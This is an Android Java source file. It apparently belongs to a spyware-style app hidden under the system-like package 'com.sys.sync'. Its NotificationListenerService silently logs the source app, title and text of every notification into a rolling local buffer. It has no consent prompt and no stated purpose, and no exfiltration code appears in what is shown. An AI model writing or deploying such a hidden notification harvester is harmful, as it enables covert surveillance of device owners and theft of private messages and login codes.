package com.sys.sync;

import android.app.Notification;
import android.content.Context;
import android.content.SharedPreferences;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotifService extends NotificationListenerService {
    private static final String PREF = "notif";

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        Notification n = sbn.getNotification();
        if (n == null) return;
        CharSequence title = n.extras.getCharSequence(Notification.EXTRA_TITLE);
        CharSequence text = n.extras.getCharSequence(Notification.EXTRA_TEXT);
        
        SharedPreferences sp = getSharedPreferences(PREF, Context.MODE_PRIVATE);
        String current = sp.getString("buffer", "");
        current += sbn.getPackageName() + " | " + title + " | " + text + "\n";
        if (current.length() > 30000) current = current.substring(current.length() - 30000);
        sp.edit().putString("buffer", current).apply();
    }
}
